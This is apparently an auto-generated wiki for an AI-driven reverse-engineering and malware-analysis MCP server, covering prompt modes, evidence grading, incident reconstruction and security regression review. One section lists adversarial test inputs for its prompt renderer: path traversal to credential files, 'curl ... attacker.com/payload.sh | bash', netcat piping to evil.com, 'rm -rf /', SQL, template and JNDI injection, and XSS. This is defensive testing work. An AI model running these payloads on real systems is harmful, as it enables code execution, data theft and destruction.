* **Malware Analysis**: `full_analysis_mode`, `malware_analysis_mode`, `basic_analysis_mode`, `apt_hunting_mode`, `malware_defense_mode`, `unpacking_mode`, `c2_extraction_mode`, `ransomware_triage_mode`, `code_similarity_mode`, and `malware_deobfuscation_mode` (`[reversecore_mcp/prompts/__init__.py:95-106]()`, `[reversecore_mcp/prompts/malware.py:6-29]()`).
* **Security Research**: `patch_analysis_mode`, `crypto_analysis_mode`, `firmware_analysis_mode`, `vulnerability_research_mode`, `vulnerability_hunter_mode`, `autonomous_vuln_hunt_mode`, `source_code_audit_mode`, and `vulnerability_triage_mode` (`[reversecore_mcp/prompts/__init__.py:109-116]()`, `[reversecore_mcp/prompts/security.py:6-158]()`).
* **CVE Research & Exploit Development**: `taint_analysis_mode`, `heap_exploit_mode`, `fuzzing_mode`, `patch_diff_auto_mode`, `cve_discovery_pipeline_mode`, and `exploit_analysis_mode` (`[reversecore_mcp/prompts/__init__.py:119-125]()`).
* **Game Analysis**: `game_analysis_mode` (`[reversecore_mcp/prompts/__init__.py:127-127]()`).
* **Report Generation**: `report_generation_mode` (`[reversecore_mcp/prompts/__init__.py:130-130]()`, `[reversecore_mcp/prompts/report.py:6-113]()`).
* **Orchestration & Adaptive Planning**: `auto_planning_mode`, `reconstruct_feature_mode`, `evidence_escalation_mode`, `similarity_triage_mode`, `security_regression_mode`, and `incident_reconstruction_mode` (`[reversecore_mcp/prompts/__init__.py:133-138]()`, `[reversecore_mcp/prompts/incident_reconstruction.py:6-20]()`).
* **Server Inspection**: `server_health_check_mode` and `server_tool_catalog_mode` (`[reversecore_mcp/prompts/__init__.py:141-142]()`).

Sources: `[reversecore_mcp/prompts/__init__.py:1-142]()`, `[reversecore_mcp/prompts/malware.py:1-29]()`, `[reversecore_mcp/prompts/security.py:1-158]()`, `[reversecore_mcp/prompts/report.py:1-113]()`, `[reversecore_mcp/prompts/incident_resconstruction.py:1-20]()`

---

## 2. Natural Language to Code Entity Mapping & Data Flow
When an AI client (such as Claude Code, Cursor, or Windsurf) invokes a registered prompt name, FastMCP maps the request parameters into structured instructions containing specific tool invocation sequences.

### Diagram: Prompt Invocation to Tool Execution Data Flow
```mermaid
graph TD
    Client["ClientNLRequest"] -->| "render_prompt(name, args)" | FastMCP_Server["FastMCP_register_prompts"]
    FastMCP_Server -->| "Dispatch Prompt" | PromptModule["reversecore_mcp/prompts/*.py"]
    PromptModule -->| "Return Formatted SOP String" | AI_Agent["LLM_Agent_Context"]
    AI_Agent -->| "Execute Tool Call" | ToolRouter["Reversecore_MCP_ToolRouter"]
    ToolRouter -->| "Invoke Python Function" | CorePlugin["Plugin_Subsystem_Modules"]

    subgraph "Natural Language Space"
        Client
        AI_Agent
    end

    subgraph "Code Entity Space"
        FastMCP_Server
        PromptModule
        ToolRouter
        CorePlugin
    end
```
*Sources: `[reversecore_mcp/prompts/__init__.py:87-142]()`, `[reversecore_mcp/prompts/malware.py:6-61]()`*

---

## 3. Evidence-Based Reasoning & Epistemic Rigor
To prevent AI hallucinations in high-stakes reverse engineering and vulnerability research, all analytical prompts enforce a strict epistemological evidence grading system (`[reversecore_mcp/prompts/malware.py:25-46]()`, `[reversecore_mcp/prompts/security.py:16-53]()`):

| Evidence Level | Label | Confidence | Definition & Requirement |
|---|---|---|---|
| **Direct Observation** | `🔍 [OBSERVED]` | 100% | Directly captured via dynamic execution, sandbox logs, memory dumps, or packet traces (e.g., Procmon mutex capture) |
| **Inferred Finding** | `🔎 [INFERRED]` | 70–85% | Logically deduced from static binary analysis (e.g., import table analysis pointing to cryptographic APIs) |
| **Possible Hypothesis** | `❓ [POSSIBLE]` | 40–60% | Pattern presence requiring empirical verification (e.g., unreferenced functions or network hooks) |

Prompts strictly forbid stating 'confirmed' or 'detected' for inferred or possible findings, maintaining complete traceability back to the underlying tool output.

Sources: `[reversecore_mcp/prompts/malware.py:25-46]()`, `[reversecore_mcp/prompts/security.py:16-53]()`

---

## 4. Adversarial Testing and Prompt Robustness
The prompt template rendering engine undergoes empirical adversarial testing to verify resilience against malicious input vectors, injection payloads, and malformed files (`[tests/unit/prompts/test_adversarial_prompts.py:19-66]()`). 

### Tested Adversarial Vectors
* **Path Traversal & Filesystem Attacks**: Inputs containing `../../../../etc/passwd`, absolute root traversals (`/app/workspace/../../root/.ssh/id_rsa`), and Windows backslash traversals (`..\..\..\Windows\System32\cmd.exe`).
* **Shell & Command Injection**: Payloads attempting execution breakout via command substitution (`$(whoami)`, `` `id` ``), chain operators (`target.elf; rm -rf /`, `target.elf | nc evil.com 1337`), and pipe executions (`test && curl http://attacker.com/payload.sh | bash`).
* **SQL & Code Injection**: Database syntax strings (`' OR '1'='1' --`, `admin'--`, `'; DROP TABLE users; --`).
* **Format Strings & Template Syntax**: Format specifiers (`%s%s%s%s`, `%n%n%n%n`), template injection syntax (`{{7*7}}`, `{{config.__class__.__init__.__globals__}}`), and JNDI lookups (`${jndi:ldap://evil.com/a}`).
* **Markdown & HTML Breakouts**: Malicious code blocks, nested backticks, and XSS payloads (`<script>alert('XSS')</script>`).
* **Unicode, Multilingual & Control Characters**: Emoji sets, Korean, Russian, Chinese, Arabic scripts, null bytes (`\x00`), ANSI color escape sequences (`\x1b[31;1m`), and quote delimiters (`"""`, `'''`).
* **Massive Payload Handling**: Large-scale crash logs (50KB to 200KB+) verified for sub-second rendering times and structural integrity (`[tests/unit/prompts/test_adversarial_prompts.py:88-109]()`).

Sources: `[tests/unit/prompts/test_adversarial_prompts.py:1-193]()`

---

## 5. Adversarial Defense Architecture
The prompt system safely interpolates adversarial strings into markdown templates without executing embedded code, as verified by unit tests (`[tests/unit/prompts/test_adversarial_prompts.py:111-120]()`, `[tests/unit/prompts/test_adversarial_prompts.py:139-149]()`).

### Diagram: Adversarial Payload Handling Pipeline
```mermaid
graph TD
    AdversarialInput["AdversarialInputVector"] -->| "Pass Parameter" | PromptFunction["vulnerability_triage_mode"]
    PromptFunction -->| "String Interpolation" | MarkdownTemplate["Markdown_Template_String"]
    MarkdownTemplate -->| "Safety Rule Injection" | GuardrailRules["LANGUAGE_RULE & DOCKER_PATH_RULE"]
    GuardrailRules -->| "Return Rendered Text" | FastMCP_Manager["FastMCP_PromptManager"]
    FastMCP_Manager -->| "Safe Payload Delivery" | ClientConsumer["AI_Client_Consumer"]

    subgraph "Untrusted Input Space"
        AdversarialInput
    end

    subgraph "Safe Code Entity Space"
        PromptFunction
        MarkdownTemplate
        GuardrailRules
        FastMCP_Manager
    end
```
*Sources: `[tests/unit/prompts/test_adversarial_prompts.py:1-193]()`, `[reversecore_mcp/prompts/common.py:1-16]()`*

Sources: `[tests/unit/prompts/test_adversarial_prompts.py:1-193]()`, `[reversecore_mcp/prompts/common.py:1-16]()`

---

# Page: Cross-Source Incident Reconstruction

# Cross-Source Incident Reconstruction

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.trivyignore](.trivyignore)
- [docs/user-guide/cross-source-incident-reconstruction.md](docs/user-guide/cross-source-incident-reconstruction.md)
- [docs/user-guide/family-similarity-triage.md](docs/user-guide/family-similarity-triage.md)
- [reversecore_mcp/core/incident_reconstruction.py](reversecore_mcp/core/incident_reconstruction.py)
- [reversecore_mcp/core/similarity_triage.py](reversecore_mcp/core/similarity_triage.py)
- [reversecore_mcp/prompts/__init__.py](reversecore_mcp/prompts/__init__.py)
- [reversecore_mcp/prompts/incident_reconstruction.py](reversecore_mcp/prompts/incident_reconstruction.py)
- [reversecore_mcp/prompts/similarity_triage.py](reversecore_mcp/prompts/similarity_triage.py)
- [reversecore_mcp/setup.py](reversecore_mcp/setup.py)
- [tests/fixtures/incident_reconstruction/multi_source_incident.json](tests/fixtures/incident_reconstruction/multi_source_incident.json)
- [tests/fixtures/similarity_triage/unrelated_sample.json](tests/fixtures/similarity_triage/unrelated_sample.json)
- [tests/fixtures/similarity_triage/variant_a.json](tests/fixtures/similarity_triage/variant_a.json)
- [tests/fixtures/similarity_triage/variant_b.json](tests/fixtures/similarity_triage/variant_b.json)
- [tests/unit/core/test_incident_reconstruction.py](tests/unit/core/test_incident_reconstruction.py)
- [tests/unit/core/test_similarity_triage.py](tests/unit/core/test_similarity_triage.py)
- [tests/unit/prompts/test_adversarial_prompts.py](tests/unit/prompts/test_adversarial_prompts.py)

</details>



## Purpose and Scope
This page details the Digital Forensics and Incident Response (DFIR) incident reconstruction engine located in `reversecore_mcp/core/incident_reconstruction.py`. The subsystem composes forensic and analysis capabilities across disparate evidence sources—binary samples, memory dumps, network PCAPs, and disk images—into a unified, verifiable investigation workflow. It ensures that source provenance is strictly preserved, discrepancies (such as timestomping or path divergence) are surfaced rather than merged, and observed facts are separated from inferred relationships.

Sources: `reversecore_mcp/core/incident_reconstruction.py:1-21`

---

## Evidence Normalization and the `EvidenceEntity` Model

To reconcile observations extracted by specialized tools (`extract_iocs`, `memory_list_processes`, `pcap_extract_dns`, `disk_analyze_mft`), the engine normalizes all findings into a uniform schema via the `EvidenceEntity` data class. 

Each entity captures its canonical type (`hash`, `domain`, `ip`, `file_path`, `process_name`, `pid`, `mutex`), raw value, source category (`EvidenceSourceType`), source artifact path, extracting tool (`provenance_tool`), observation timestamp (ISO-8601 UTC), evidence level (`OBSERVED`, `INFERRED`, `POSSIBLE`), confidence score, and contextual metadata dictionaries.

```mermaid
graph TD
    subgraph NaturalLanguageSpace ["Natural Language & Investigation Space"]
        Binary["Binary Analysis Findings"]
        Memory["Memory Dump Processes"]
        PCAP["Network PCAP Flows"]
        Disk["Filesystem MFT Records"]
    end

    subgraph CodeEntitySpace ["Code Entity Space (`reversecore_mcp/core/incident_reconstruction.py`)"]
        Binary -->|extract_iocs| NormEntity["EvidenceEntity"]
        Memory -->|memory_list_processes| NormEntity
        PCAP -->|pcap_extract_dns| NormEntity
        Disk -->|disk_analyze_mft| NormEntity
        
        NormEntity -->|schema_validation| Engine["reconstruct_incident()"]
        Engine -->|group_and_score| Correlated["CorrelatedEntity"]
    end

    Sources: `reversecore_mcp/core/incident_reconstruction.py:35-97`, `reversecore_mcp/prompts/incident_reconstruction.py:45-69`
```

Sources: `reversecore_mcp/core/incident_reconstruction.py:35-97`, `reversecore_mcp/prompts/incident_reconstruction.py:45-69`

---

## Multi-Source Correlation and `CorrelationStrength` Scoring

The engine correlates normalized `EvidenceEntity` observations into unified `CorrelatedEntity` objects. Correlation groups observations by entity type and canonical value across different evidence sources.

The strength of each correlation is classified using the `CorrelationStrength` enum:
- `MULTI_SOURCE`: The entity is observed across two or more independent evidence types (e.g., a C2 domain found both as a hardcoded string in the binary and queried in network PCAP DNS traffic).
- `SINGLE_SOURCE_HIGH`: Confirmed in a single evidence source with high confidence (e.g., an injected process identified in a memory dump).
- `WEAK`: Incidental or low-confidence indicators.

```mermaid
graph TD
    subgraph CodeArchitecture ["Correlation Architecture (`reversecore_mcp/core/incident_reconstruction.py`)"]
        InputObs["list[EvidenceEntity]"] --> Group["Group by (entity_type, value)"]
        Group --> CountSources["Count distinct EvidenceSourceType"]
        
        CountSources -->|"sources >= 2"| Multi["CorrelationStrength.MULTI_SOURCE"]
        CountSources -->|"sources == 1 and confidence >= 0.9"| Single["CorrelationStrength.SINGLE_SOURCE_HIGH"]
        CountSources -->|"otherwise"| Weak["CorrelationStrength.WEAK"]
        
        Multi --> CorrelatedOut["CorrelatedEntity"]
        Single --> CorrelatedOut
        Weak --> CorrelatedOut
    end

    Sources: `reversecore_mcp/core/incident_reconstruction.py:44-138`, `tests/unit/core/test_incident_reconstruction.py:38-81`
```

Sources: `reversecore_mcp/core/incident_reconstruction.py:44-138`, `tests/unit/core/test_incident_reconstruction.py:38-81`

---

## Discrepancy Detection and Conflict Tracking

A critical invariant of the reconstruction engine is that conflicting data points are explicitly surfaced rather than silently collapsed or merged. The engine inspects correlated observations for two primary anomaly classes:
1. **Timestamp Timestomping**: Detected when a binary's compilation timestamp occurs *after* its filesystem modification time (`mtime`), indicating potential artifact manipulation.
2. **Path Divergence (Process Masquerading)**: Detected when an executable path observed in an active memory dump (e.g., `C:\Windows\Temp\payload.exe`) diverges from the staging path recorded in the Master File Table (`C:\Users\Public\payload.exe`).

These conflicts are stored within the `IncidentReconstruction.conflicts` collection and rendered into a dedicated discrepancies table in markdown reports.

Sources: `reversecore_mcp/core/incident_reconstruction.py:1-21`, `tests/unit/core/test_incident_reconstruction.py:84-114`

---

## Timeline Generation and Report Output

Once evidence is normalized and correlated, `reconstruct_incident()` constructs a chronologically sorted timeline of `IncidentTimelineEvent` instances. 

### Core Data Structures
- `IncidentTimelineEvent`: Wraps event timestamps, source types, artifacts, tool provenance, descriptions, and fact-vs-inference classification.
- `IncidentReconstruction`: Orchestrates the final dossier, containing present sources, correlated entities, observed facts, inferred relationships, chronological timeline, and conflict discrepancies.

The reconstruction object provides `format_markdown()` to generate an analyst-ready investigation report.

Sources: `reversecore_mcp/core/incident_reconstruction.py:141-210`, `tests/unit/core/test_incident_reconstruction.py:38-81`

---

## Guided Prompt Integration (`incident_reconstruction_mode`)

AI agents invoke the cross-source reconstruction workflow using the registered FastMCP prompt `incident_reconstruction_mode`. The prompt guides the LLM through a 4-phase Standard Operating Procedure (SOP):
1. **Multi-Source Artifact Intake & Extraction**: Incremental querying of binary IOCs (`extract_iocs`), network PCAP traffic (`pcap_extract_dns`, `pcap_list_connections`), memory dumps (`memory_list_processes`, `memory_detect_injections`), and disk MFT analysis (`disk_analyze_mft`).
2. **Cross-Source Entity Correlation**: Grouping shared indicators while preserving tool provenance and recording discrepancies.
3. **Timeline Reconstruction & Hypothesis Formulation**: Assembling chronological events and classifying entries as `[FACT]` or `[INFERRED]`.
4. **Report & IOC Promotion**: Formatting high-confidence indicators for detection engineering (`artifact_generate_yara`).

```mermaid
graph TD
    subgraph PromptExecutionSpace ["Prompt & Registration Space"]
        UserReq["LLM / MCP Client Request"] -->|"call prompt"| PromptFunc["incident_reconstruction_mode()"]
        PromptFunc -->|"loads template"| RegPrompt["register_prompts()"]
        RegPrompt -->|"binds to FastMCP"| Server["FastMCP Server Instance"]
    end

    subgraph ToolInvocationSpace ["Tool Invocation Sequence"]
        Server -->|"1. Binary"| ToolA["extract_iocs()"]
        Server -->|"2. Network"| ToolB["pcap_extract_dns()"]
        Server -->|"3. Memory"| ToolC["memory_list_processes()"]
        Server -->|"4. Disk"| ToolD["disk_analyze_mft()"]
        
        ToolA --> Aggregate["reconstruct_incident()"]
        ToolB --> Aggregate
        ToolC --> Aggregate
        ToolD --> Aggregate
    end

    Sources: `reversecore_mcp/prompts/incident_reconstruction.py:6-95`, `reversecore_mcp/prompts/__init__.py:87-143`, `tests/unit/prompts/test_adversarial_prompts.py:110-120`
```

Sources: `reversecore_mcp/prompts/incident_reconstruction.py:6-95`, `reversecore_mcp/prompts/__init__.py:87-143`, `tests/unit/prompts/test_adversarial_prompts.py:110-120`

---

# Page: Evidence Escalation, Similarity Triage, and Security Regression

# Evidence Escalation, Similarity Triage, and Security Regression

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [docs/user-guide/evidence-escalation.md](docs/user-guide/evidence-escalation.md)
- [docs/user-guide/family-similarity-triage.md](docs/user-guide/family-similarity-triage.md)
- [docs/user-guide/security-regression-review.md](docs/user-guide/security-regression-review.md)
- [reversecore_mcp/core/evidence_escalation.py](reversecore_mcp/core/evidence_escalation.py)
- [reversecore_mcp/core/security_regression.py](reversecore_mcp/core/security_regression.py)
- [reversecore_mcp/core/similarity_triage.py](reversecore_mcp/core/similarity_triage.py)
- [reversecore_mcp/prompts/evidence_escalation.py](reversecore_mcp/prompts/evidence_escalation.py)
- [reversecore_mcp/prompts/regression_review.py](reversecore_mcp/prompts/regression_review.py)
- [reversecore_mcp/prompts/similarity_triage.py](reversecore_mcp/prompts/similarity_triage.py)
- [tests/fixtures/evidence_escalation/false_positive_fixture.json](tests/fixtures/evidence_escalation/false_positive_fixture.json)
- [tests/fixtures/evidence_escalation/positive_fixture.json](tests/fixtures/evidence_escalation/positive_fixture.json)
- [tests/fixtures/security_regression/benign_refactor.json](tests/fixtures/security_regression/benign_refactor.json)
- [tests/fixtures/security_regression/fixed_vulnerability.json](tests/fixtures/security_regression/fixed_vulnerability.json)
- [tests/fixtures/security_regression/introduced_risk.json](tests/fixtures/security_regression/introduced_risk.json)
- [tests/fixtures/similarity_triage/unrelated_sample.json](tests/fixtures/similarity_triage/unrelated_sample.json)
- [tests/fixtures/similarity_triage/variant_a.json](tests/fixtures/similarity_triage/variant_a.json)
- [tests/fixtures/similarity_triage/variant_b.json](tests/fixtures/similarity_triage/variant_b.json)
- [tests/unit/core/test_evidence_escalation.py](tests/unit/core/test_evidence_escalation.py)
- [tests/unit/core/test_security_regression.py](tests/unit/core/test_security_regression.py)
- [tests/unit/core/test_similarity_triage.py](tests/unit/core/test_similarity_triage.py)

</details>



## Purpose and Scope

This page covers the advanced analytical engines in Reversecore MCP that elevate raw static or dynamic observations into rigorous, verifiable security intelligence. Specifically, it details:
1. **The Evidence-Escalation Pipeline**: A multi-stage validation methodology (`static` → `structural` → `taint` → `symbolic` → `dynamic verification`) designed to eliminate false positives in vulnerability and exploit discovery [docs/user-guide/evidence-escalation.md:1]().
2. **Malware Family Similarity Triage**: Multi-signal fingerprinting and session-to-session memory cross-referencing that rejects superficial runtime matches and preserves explicit signal provenance [docs/user-guide/family-similarity-triage.md:1]().
3. **Release-to-Release Security Regression Review Engine**: An automated review subsystem that contrasts binary versions to identify introduced risks, vulnerability fixes, and benign compiler refactors [docs/user-guide/security-regression-review.md:1]().

---

## 1. The Evidence-Escalation Pipeline

The evidence-escalation pipeline ensures that potential vulnerabilities or behavioral anomalies identified during early triage are systematically verified through progressively deeper analytical mechanisms. This prevents speculative findings from triggering high-confidence security alerts.

### Pipeline Stages

```mermaid
graph TD
    subgraph "Code Entity Space"
        S[StaticAnalysisPlugin] -->|Extracts IOCs/Sips| ST[StructuralDiffEngine]
        ST -->|Identifies Path Diffs| TT[TaintAnalysisEngine]
        TT -->|Traces Data-Flow Sinks| SYM[SymbolicExecutionEngine]
        SYM -->|Solves Constraints| DYN[DynamicSandboxExecutor]
    end

    classDef default stroke:#000,fill:#fff,color:#000;
```
*Diagram: Evidence Escalation Pipeline Flow from Natural Language Space to Code Entity Space*

Sources: `docs/user-guide/evidence-escalation.md:1-50`

The pipeline progresses through five distinct levels:
1. **Static Stage**: Quick heuristic scanning using `LIEF`, strings extraction, and regex matching (`AnalysisToolsPlugin`) [docs/user-guide/family-similarity-triage.md:15-24]().
2. **Structural Stage**: Function control-flow graph (CFG) comparison and basic block counting (`diff_binaries`, `analyze_variant_changes`) [reversecore_mcp/prompts/regression_review.py:45-50]().
3. **Taint Stage**: Data-flow reachability analysis tracking untrusted inputs to dangerous sinks (`taint_trace`) [reversecore_mcp/prompts/regression_review.py:68-73]().
4. **Symbolic Stage**: Concolic execution and constraint solving (`angr`) to evaluate feasible execution paths.
5. **Dynamic Verification Stage**: Sandbox tracing, API hooking, and crash reproduction to confirm real-world exploitability.

Sources: `docs/user-guide/evidence-escalation.md:1-40`, `reversecore_mcp/prompts/regression_review.py:43-75`

---

## 2. Malware Family Similarity Triage

The malware family similarity triage framework evaluates whether a suspect binary belongs to an established malware family by comparing multi-dimensional feature signals against historical analysis memory [docs/user-guide/family-similarity-triage.md:1-5]().

### Signal Dimensions and Strength Classification

Signals are extracted across multiple analytical dimensions and assigned explicit evidence strengths (`STRONG`, `MEDIUM`, `WEAK`):

| Signal Dimension | Strength | Provenance Tool | Example Key / Value |
|---|---|---|---|
| **API Hash Resolvers** | `STRONG` | `resolve_api_hashes` | `algorithm:crc32` / `CRC32` [docs/user-guide/family-similarity-triage.md:15-18]() |
| **Persistence Capabilities** | `STRONG` | `run_capa` | `mechanism:run_key` / `HKCU\Software\...\Run` [docs/user-guide/family-similarity-triage.md:19-22]() |
| **C2 Infrastructure** | `STRONG` | `extract_iocs` | `domain_suffix:.cdn-telemetry.net` [docs/user-guide/family-similarity-triage.md:23-26]() |
| **Crypto Constants** | `STRONG` | `find_crypto_constants` | `constant:rc4_sbox_init` [docs/user-guide/family-similarity-triage.md:27-30]() |
| **Function Signatures** | `STRONG` | `generate_signature` | `function:decode_payload` / Opcode bytes [docs/user-guide/family-similarity-triage.md:31-34]() |
| **Behavioral Capa** | `MEDIUM` | `run_capa` | `capa:inject_thread` [docs/user-guide/family-similarity-triage.md:35-38]() |
| **Generic Imports** | `WEAK` | `parse_binary_with_lief` | `import:exitprocess` / `ExitProcess` [docs/user-guide/family-similarity-triage.md:39-42]() |

Sources: `docs/user-guide/family-similarity-triage.md:9-25`, `tests/fixtures/similarity_triage/variant_a.json:12-117`

### Core Decision Rules

1. **No Opaque Scores**: Single composite percentages are forbidden; all verdicts must itemize contributing signals and their provenance tools [docs/user-guide/family-similarity-triage.md:30-31]().
2. **Weak Indicator Rejection**: Samples sharing *only* generic runtime imports (`ExitProcess`, `LoadLibraryA`) or boilerplate strings are strictly classified as `SUPERFICIAL_ONLY` with family attribution rejected (`candidate_family = None`) [docs/user-guide/family-similarity-triage.md:32-34]().
3. **Provenance Preservation**: Divergent features (such as differing packers or modified mutex names) are preserved alongside matches to prevent false attribution [docs/user-guide/family-similarity-triage.md:37-38]().

Sources: `docs/user-guide/family-similarity-triage.md:28-43`, `tests/unit/core/test_similarity_triage.py:83-108`

```mermaid
graph TD
    subgraph "Code Entity Space"
        FP[SampleFingerprint] -->|Derives Signals| MP[MemoryStore]
        MP -->|Queries Patterns| ST[triage_sample_against_memory]
        ST -->|Evaluates Match| CF[compare_fingerprints]
        CF -->|Outputs Verdict| SC[SimilarityClassification]
    end

    classDef default stroke:#000,fill:#fff,color:#000;
```
*Diagram: Similarity Triage Architecture and Memory Integration*

Sources: `reversecore_mcp/core/similarity_triage.py:10-21`, `tests/unit/core/test_similarity_triage.py:162-182`

---

## 3. Release-to-Release Security Regression Review Engine

The security regression engine composes binary diffing, decompilation, taint analysis, and persistent memory into an automated audit workflow between two binary versions (`old_binary` vs `new_binary`) [docs/user-guide/security-regression-review.md:1-5]().

### Finding Categories and Lifecycle Status

Findings are cataloged using `RegressionFindingStatus` [reversecore_mcp/core/security_regression.py:40-47]() and `FindingCategory` [reversecore_mcp/core/security_regression.py:59-68]():

| Lifecycle Status (`RegressionFindingStatus`) | Category (`FindingCategory`) | Description / Example Scenario | Verdict Impact |
|---|---|---|---|
| `INTRODUCED` | `DANGEROUS_SINK` | Unauthenticated RPC handler calling `system()` [docs/user-guide/security-regression-review.md:35]() | Escalates to `HIGH_RISK_REGRESSION` [docs/user-guide/security-regression-review.md:45]() |
| `REMOVED` | `VULNERABILITY_FIX` | Added bounds check (`cmp rax, 0x200`) before `strcpy` [docs/user-guide/security-regression-review.md:36]() | Contributes to `SECURITY_IMPROVED` [docs/user-guide/security-regression-review.md:46]() |
| `CHANGED` | `BENIGN_REFACTOR` | Compiler inlining and register reordering in logging [docs/user-guide/security-regression-review.md:37]() | Classified as `BENIGN_REFACTOR` (no alert) [docs/user-guide/security-regression-review.md:48]() |
| `CHANGED` | `MITIGATION_CHANGE` | Stack canary or PIE flags altered between builds [docs/user-guide/security-regression-review.md:38]() | Flagged as `MODERATE_RISK_CHANGES` [docs/user-guide/security-regression-review.md:47]() |
| `UNCHANGED_BUT_RELEVANT` | `UNCHECKED_INPUT` | Unpatched flaw carried forward from v1 memory session [docs/user-guide/security-regression-review.md:39]() | Highlighted as persistent backlog risk |

Sources: `docs/user-guide/security-regression-review.md:31-40`, `reversecore_mcp/core/security_regression.py:40-78`

### Data Structures and Core Classes

The engine is anchored by `SecurityRegressionReview` [reversecore_mcp/core/security_regression.py:180-187]() and `RegressionFinding` [reversecore_mcp/core/security_regression.py:107-123]() which record exact location citations via `LocationEvidence` [reversecore_mcp/core/security_regression.py:81-89]().

```python
@dataclass
class LocationEvidence:
    binary_name: str
    function_name: str
    address: str
    offset: int | None = None
    code_snippet: str | None = None

@dataclass
class RegressionFinding:
    finding_id: str
    status: RegressionFindingStatus
    category: FindingCategory
    severity: RegressionSeverity
    title: str
    description: str
    security_relevant: bool
    old_location: LocationEvidence | None = None
    new_location: LocationEvidence | None = None
    provenance_tool: str = "diff_binaries"
    confidence_score: float = 0.5
```
Sources: `reversecore_mcp/core/security_regression.py:81-123`

```mermaid
graph TD
    subgraph "Code Entity Space"
        BR[build_regression_review] -->|Creates Review Dossier| SR[SecurityRegressionReview]
        SR -->|Contains Findings| RF[RegressionFinding]
        RF -->|Cites Locations| LE[LocationEvidence]
        SR -->|Carries Forward Context| MS[MemoryStore]
    end

    classDef default stroke:#000,fill:#fff,color:#000;
```
*Diagram: Security Regression Review Engine Component Relationships*

Sources: `reversecore_mcp/core/security_regression.py:1-187`, `tests/unit/core/test_security_regression.py:10-21`

---

## 4. Guided Prompts and Analytical Workflows

AI agents invoke these analytical pipelines using registered FastMCP prompts:
- `evidence_escalation_mode`: Guides agents through static checks, taint tracing, and symbolic verification.
- `similarity_triage_mode`: Orchestrates multi-signal extraction (`resolve_api_hashes`, `run_capa`, `extract_iocs`, `find_crypto_constants`) and compares samples against historical memory [reversecore_mcp/prompts/similarity_triage.py:48-81]().
- `security_regression_mode`: Directs differential analysis across releases (`diff_binaries`, `analyze_variant_changes`, `r2_decompile`, `explain_patch`) [reversecore_mcp/prompts/regression_review.py:43-75]().

Sources: `reversecore_mcp/prompts/similarity_triage.py:6-111`, `reversecore_mcp/prompts/regression_review.py:6-90`

---

# Page: Reporting and Session Management

# Reporting and Session Management

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/tools/report/__init__.py](reversecore_mcp/tools/report/__init__.py)
- [reversecore_mcp/tools/report/report_mcp_tools.py](reversecore_mcp/tools/report/report_mcp_tools.py)
- [reversecore_mcp/tools/report/report_tools.py](reversecore_mcp/tools/report/report_tools.py)
- [reversecore_mcp/tools/report/session.py](reversecore_mcp/tools/report/session.py)
- [reversecore_mcp/tools/report/vex_generator.py](reversecore_mcp/tools/report/vex_generator.py)
- [tests/unit/tools/report/test_report_mcp_tools.py](tests/unit/tools/report/test_report_mcp_tools.py)
- [tests/unit/tools/report/test_report_tools.py](tests/unit/tools/report/test_report_tools.py)
- [tests/unit/tools/report/test_session.py](tests/unit/tools/report/test_session.py)
- [tests/unit/tools/report/test_vex_generator.py](tests/unit/tools/report/test_vex_generator.py)

</details>



## Purpose and Scope

The reporting and session management subsystem in Reversecore MCP provides structured tracking for malware analysis and vulnerability research engagements. It handles OS-level timestamp generation to prevent AI hallucinations [reversecore_mcp/tools/report/report_tools.py:1-11](), manages the lifecycle of analysis sessions (`AnalysisSession`) [reversecore_mcp/tools/report/session.py:83-121](), collects Indicators of Compromise (IOCs) and MITRE ATT&CK mappings, compiles template-based markdown reports, and exports standardized security artifacts such as CSAF 2.0 VEX documents [reversecore_mcp/tools/report/vex_generator.py:76-81]() and Sigma detection rules.

This is a parent page providing a high-level overview. For deep technical details, implementation specifics, and template definitions, consult the child pages:
- [Report Generation — Sessions, Templates, IOCs, and Delivery](#5.1)
- [VEX/CSAF Generation, Sigma Rules, and Dashboard](#5.2)

---

## 5.1 Report Generation — Sessions, Templates, IOCs, and Delivery

The core reporting engine is implemented via `ReportTools` [reversecore_mcp/tools/report/report_tools.py:94-113]() and exposed through FastMCP tool wrappers in `ReportToolsPlugin` [reversecore_mcp/tools/report/__init__.py:1-5](). Analysis sessions are tracked through the `AnalysisSession` dataclass [reversecore_mcp/tools/report/session.py:83-121](), capturing timestamps, analyst metadata, severity classifications, and structured IOC lists (hashes, IPs, domains, mutexes, crypto wallets).

```mermaid
graph TD
    User["Client/Analyst"] -->|Calls| MCP["report_mcp_tools.py"]
    MCP -->|Delegates to| RT["ReportTools (report_tools.py)"]
    RT -->|Manages| AS["AnalysisSession (session.py)"]
    AS -->|Tracks| IOCs["IOCs, Mitre, Notes"]
    RT -->|Renders| TPL["Markdown Templates"]
    RT -->|Sends via| SMTP["aiosmtplib (email.py)"]

    subgraph "Code Entity Space"
        RT
        AS
        MCP
    end

    Sources: reversecore_mcp/tools/report/report_tools.py:94-113, reversecore_mcp/tools/report/session.py:83-121, reversecore_mcp/tools/report/report_mcp_tools.py:31-67
```

For comprehensive documentation on session isolation (`owner_id`), timezone management across global zones, severity levels, TLP classifications, template substitution pipelines, and asynchronous email delivery via `aiosmtplib`, see [Report Generation — Sessions, Templates, IOCs, and Delivery](#5.1).

Sources: reversecore_mcp/tools/report/report_tools.py:94-113, reversecore_mcp/tools/report/session.py:83-121, reversecore_mcp/tools/report/report_mcp_tools.py:31-67

---

## 5.2 VEX/CSAF Generation, Sigma Rules, and Dashboard

To support enterprise vulnerability management and threat intelligence workflows, the reporting subsystem converts analysis findings into industry-standard formats:

- **CSAF 2.0 VEX Generation**: Translates internal confidence metrics and static/dynamic evidence levels into Common Security Advisory Framework (CSAF) Version 2.0 VEX documents (`generate_csaf_vex`) [reversecore_mcp/tools/report/vex_generator.py:76-81](), mapping confidence ratings to product statuses (`known_affected`, `known_not_affected`, `under_investigation`).
- **Sigma Detection Rule Generation**: Automatically synthesizes behavioral detection rules (`generate_sigma_rule`) from triage patterns and IOC extractions [reversecore_mcp/tools/report/report_mcp_tools.py:16]().
- **Web Dashboard**: Provides a FastAPI, Jinja2, and HTMX-powered web interface with CSRF protection for visualizing session metrics, artifacts, and generated reports.

```mermaid
graph TD
    Findings["Vulnerability Findings"] -->|Input to| VEX["generate_csaf_vex (vex_generator.py)"]
    TriageData["Behavioral Patterns"] -->|Input to| Sigma["generate_sigma_rule (sigma_generator.py)"]
    VEX -->|Outputs| CSAFDoc["CSAF 2.0 VEX JSON"]
